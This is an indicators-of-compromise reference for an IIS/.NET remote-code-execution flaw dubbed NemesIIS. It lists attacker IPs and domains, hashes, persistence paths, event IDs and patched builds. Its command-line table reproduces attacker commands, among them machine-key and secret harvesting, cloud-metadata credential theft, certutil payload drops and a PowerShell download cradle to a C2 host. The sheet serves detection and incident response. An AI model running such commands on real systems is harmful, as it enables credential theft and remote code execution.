# Indicators of compromise: CVE-2026-142748 (NemesIIS)

Indicators are defanged here (`[.]`, `hxxp`). The script uses the refanged values.
Random parts change on every host, so match on the fixed parts.

Sources: **FE** = Field Effect (updated 2026-12-10), **R7** = Rapid7 (2026-12-09),
**T** = Tenable (2026-12-09). FE also cites Sophos, Blackpoint Cyber and other researchers.

## Network

| Indicator | Type | Context | Source |
|---|---|---|---|
| 38.107.226[.]234, 23.166.88[.]228, 68.168.29[.]23, 67.220.7[.]79, 23.166.88[.]28, 38.114.120[.]119, 38.91.106[.]108, 38.75.137[.]171, 68.168.29[.]21, 23.166.88[.]129, 169.197.142[.]15, 67.220.73[.]34, 38.143.66[.]60, 67.220.85[.]202, 68.164.5[.]119, 38.91.107[.]112 | IP | Exploitation source IPs | R7 |
| 38.33.137[.]165 (ports 21053, 30858) | IP | Cobalt Strike C2 / loader host | R7 |
| 149.104.111[.]71 | IP | Variant D loader (`/x`, `/nw.exe`, `/hit`) | FE |
| 179.43.175[.]22, 179.43.175.22.nip[.]io | IP / domain | Variant E (`avkiller_2d.zip`, `v8agent.exe`) | FE |
| 45.248.9[.]172:8518 | IP | `cve.exe` download | FE |
| 45.86.68[.]64 | IP | `1.ps1` in-memory loader | FE |
| 132.243.175[.]158:8008 | IP | Payload source | FE (Sophos) |
| 129.226.91[.]205:8081 | IP | PowerShell reverse shell | FE (researchers) |
| 38.102.85[.]181 | IP | Invoke-ConPtyShell host | FE (researchers) |
| 45.39.198[.]18, c05.45-39-198-18.sslip[.]io | IP / domain | `install.ps1` source / C2 | FE (researchers) |
| filebin[.]net/nemesiis2026/ | URL | Script staging | FE |
| 888317[.]xyz | Domain | TDGate C2 | FE (Blackpoint) |
| td-pool-01.f1push-eino.workers[.]dev | Domain | TDGate config | FE |
| gulf.moneroocean[.]stream:443 | Domain | Mining pool | FE |
| kaquanhao.oss-cn-hongkong[.]aliyuncs[.]com | Domain | NukeRAT download | FE (researchers) |
| `/Swagger/Display/ver2/v9.26/cloud/2A8GE`, `/Swagger/Define/ver2/v4.01/cloud/XLNZ7` | URI | Cobalt Strike GET/POST | R7 |
| `Mozilla/5.0 (Windows; U; Windows NT 5.1; fr; rv:1.9.2) Gecko/20100115 Firefox/3.6` | User-Agent | Cobalt Strike beacon | R7 |

## File hashes (SHA-256)

| Hash | File | Source |
|---|---|---|
| 49802358d111c1e28a9919f50cc3e42f146381ec27bf3135c32035866ff3f377 | Wmdrb (Cobalt Strike loader) | R7 |
| 92e0ef107b8f1091b57d552075417d246cb2ece5abef48c85da58d63c4bb7bbd | Variant D loader script | FE |
| f004643fe2538eae4051661e0a567498d46c81c934bf0e0a8ea2ed454e39cc41 | nw.exe (TDGate RAT / miner) | FE |
| 848b00a1917641c94c516f7df6f76cd15430067227fdcb8dbefb75645c8f2259 | cve.exe | FE |
| 64e12790ce9c2034a88f5ab07bbce5ff7f44a0709e06b908a52df239b0ab8cdb | WINMM.dll (side-loaded) | FE |
| 9783cdd475c54ec21a035b5035c80329fa14be830c71c7c133de06ed98ad86d8 | zoom.exe (legit signed, used for side-loading) | FE |
| a976f0d51770b827dc18a34203d5553d09c95834183e8a614b648ce5f8963e01 | config_oegzvp.tmp (encrypted payload) | FE |

## Host: files, tasks, registry

| Indicator | Context | Source |
|---|---|---|
| `C:\ProgramData\winsvc.exe` | Variant E payload | FE |
| Scheduled tasks `WinComponent`, `WinUpdate`, `WinWatchdog` | Variant E persistence | FE |
| `WinComponent` value in HKLM/HKCU `...\CurrentVersion\Run` | Variant E persistence | FE |
| `C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\WinComponent.lnk` | Variant E persistence | FE |
| `zoom.exe` + `WINMM.dll` in a `W<number>` folder under Temp | DLL side-loading | FE |
| `svchost.exe` in Temp, run with `--bypass` / `--nosb` | TDGate / Stratum relay | FE |
| `C:\Windows\Temp\svc.exe`, `p.ps1`, `gp.exe` (GodPotato), `iis2.exe`, `nm-helper.exe` | Payloads | FE |
| `%TEMP%\o`, `%TEMP%\e`, `%TEMP%\s.b64` | Command output / web shell staging | FE |
| `C:\Windows\Temp\o_<6 chars>.txt`, `KB<digits>.tmp`, `nmx_<8 hex>.txt`, `hdbnljaf*` | Command output | FE, R7 |
| `C:\inetpub\wwwroot\w<8 hex>.aspx` (parameter `p`) | Web shell | FE |
| `zz_probe.txt` in web roots | Writable-directory probe | FE |
| `C:\Users\Public\AGHelper_x64.exe` | Hands-on tool | FE |

## Command lines (children of w3wp.exe)

| Pattern | Context | Source |
|---|---|---|
| `cmd /c whoami&echo RCE:&set /a <8 digits>-1` | Variant A test | FE, R7 |
| `cmd.exe /c echo HG<8 hex> && whoami` | Variant B test | FE |
| `powershell -NoP -NonI -Exec Bypass -EncodedCommand` | Variant C probe | FE |
| `powershell.exe iex(irm('http:{0}{0}…'-f[char]47))` | Variant D | FE |
| `echo NEMESIIS-RCE:<id>-<host>$&whoami`, `echo NMT…`, `ENDNMSS`, `NEMESIIS-END`, `@@<10 hex>:<n>:B@@` | Tool markers | FE, R7 |
| `findstr /s /i /c:machineKey …\Config\*.config` + `reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys /s` | Machine key theft | FE, R7 |
| `findstr /i "physicalPath" …\applicationHost.config` | Web root lookup | FE |
| `certutil -decode` / `certutil -urlcache -split -f` | Payload / web shell drop | FE |
| `(echo\|set /p=<base64>)` repeated | Chunked file upload | FE |
| `findstr /si /i /m "password … AWS_ACCESS_KEY_ID … DATABASE_URL"` | Secret harvesting | FE |
| `curl.exe` to `169.254.169.254` / `metadata.google.internal` | Cloud credential theft | FE |
| `netsh wlan show profiles` | Wi-Fi credential discovery | FE |
| `IEX ((new-object net.webclient).downloadstring('hxxp://38.33.137[.]165:30858/Wmdrb'))` | Cobalt Strike | R7 |

## IIS logs

| Pattern | Context | Source |
|---|---|---|
| `%e2%80%9c`, `%e2%80%9d` (encoded smart quotes) | Exploit requests | FE |
| Requests for `default.aspx` under `WinSxS` | Public PoC | FE |
| Very long URLs of a repeated character, `...` path segments | Exploit requests | FE |
| Requests to `w<8 hex>.aspx` with parameter `p` | Web shell use | FE |

## Event IDs

| Event | Meaning |
|---|---|
| Security 4688 / Sysmon 1 | Process started by `w3wp.exe` |
| Security 4663 | `w3wp.exe` read WinSxS `default.aspx` (needs file auditing set beforehand; FE) |
| System 7045 / Security 4697 | Service installed |
| Security 4698 / TaskScheduler 106 | Scheduled task created |
| PowerShell 4104 | Script block (download cradles, harvesting) |
| Application 1316 | ViewState verification failed (forged ViewState with stolen/old key) |

## Fixed versions (December 8, 2026)

| .NET Framework | Fixed build |
|---|---|
| 3.5 | 2.0.50727.8990 / .9077 / .9192 (by Windows version) |
| 4.6.2 – 4.7.2 | 4.7.4152.0 |
| 4.8 | 4.8.4813.0 |
| 4.8.1 | 4.8.9366.0 (4.8.10011.0 on Windows 11 26H2) |

Windows Server KBs (R7): 2016 KB5134786 / KB5137295 · 2019 KB5137290 / KB5137289 ·
2022 KB5137287 / KB5137284 · 2025 KB5137282.
